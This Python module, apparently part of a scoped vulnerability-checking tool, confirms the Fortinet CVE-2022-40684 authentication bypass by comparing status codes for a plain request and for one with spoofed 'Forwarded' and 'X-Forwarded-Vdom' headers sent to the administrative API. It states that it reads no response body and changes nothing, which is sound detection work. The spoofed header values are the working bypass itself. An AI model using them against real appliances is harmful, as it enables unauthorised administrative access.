"""CVE-2022-40684 Fortinet administrative interface bypass — confirmation only.

Pilot module: NOT wired into CHECK_FUNCS or any route.

Proves: an unauthenticated request to an administrative API route is answered
200 only when the documented forwarding headers are present, i.e. the request
is treated as local.

Deliberately does NOT: read the response body, PUT/POST anything, add an
administrator, change configuration or follow up on the 200.
"""
from __future__ import annotations

from dataclasses import replace

ADMIN_PATH = "/api/v2/cmdb/system/admin"
# Documented shape: the appliance trusts these headers as a local-origin claim.
SPOOF_HEADERS = {
    "Forwarded": 'by="127.0.0.1";for="127.0.0.1";proto=http;host=',
    "X-Forwarded-Vdom": "root",
}
DENIED = (401, 403)


def _checks():
    from app import checks
    return checks


def _result(finding: dict, verdict: str, summary: str, exchanges, evidence: str = ""):
    c = _checks()
    tail = exchanges[-1] if exchanges else None
    return replace(
        c.CheckResult(verdict, summary, evidence, finding["hostname"], c._now()),
        request_line=tail.request_line if tail else "",
        response_excerpt=tail.response_excerpt if tail else "")


def check_fortinet_auth_bypass(finding: dict, inputs: dict, project):
    c = _checks()
    base = (inputs.get("url") or f"https://{finding['hostname']}/").strip()
    try:
        c._checked_host(base, project, finding["hostname"])
    except PermissionError as exc:
        return c.CheckResult("error", f"scope refusal: {exc}", "",
                             finding["hostname"], c._now())
    except ValueError as exc:
        return c.CheckResult("error", f"bad URL: {exc}", "",
                             finding["hostname"], c._now())

    target = base.rstrip("/") + ADMIN_PATH
    exchanges: list = []
    try:
        plain, _, _ = c._http("GET", target, follow_redirects=False,
                              capture=exchanges)
        spoofed, _, _ = c._http("GET", target, headers=dict(SPOOF_HEADERS),
                                follow_redirects=False, capture=exchanges)
    except (OSError, ValueError, TimeoutError) as exc:
        return _result(finding, "error", f"request failed: {exc}", exchanges)

    evidence = (f"plain GET {ADMIN_PATH} -> {plain}; "
                f"same GET with Forwarded + X-Forwarded-Vdom -> {spoofed} "
                "(statuses only, body never read)")
    if spoofed == 200 and plain in DENIED:
        return _result(finding, "confirmed",
                       "administrative API answered 200 to an unauthenticated "
                       "request only when the forwarding headers were present — "
                       "request treated as local (reachability only, no body read)",
                       exchanges, evidence)
    if spoofed == 200 and plain == 200:
        return _result(finding, "inconclusive",
                       "the route answered 200 with and without spoofing — it "
                       "may be readable by design, so the bypass is unproven",
                       exchanges, evidence)
    if spoofed in DENIED:
        return _result(finding, "not_found",
                       f"spoofed request refused ({spoofed}) — forwarding "
                       "headers are not trusted",
                       exchanges, evidence)
    return _result(finding, "inconclusive",
                   f"unexpected statuses (plain {plain}, spoofed {spoofed}) — "
                   "review the evidence", exchanges, evidence)
